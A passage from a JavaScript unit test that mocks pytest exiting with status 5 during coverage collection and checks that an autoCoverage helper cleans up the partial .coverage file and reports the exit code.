      if (cmd === 'pytest' && args.includes('--cov')) {
        realFs.writeFileSync(path.join(tmp, '.coverage'), 'partial data');
        return { status: 5, error: undefined };
      }
      return cmd === 'pytest' ? { status: 0, error: undefined } : { status: 1, error: undefined };
    });

    const result = autoCoverage(tmp);
    expect(result.generatedPaths).toEqual([]);
    expect(realFs.existsSync(path.join(tmp, '.coverage'))).toBe(false);
    expect(result.hint).toContain('exited 5');
  });
});
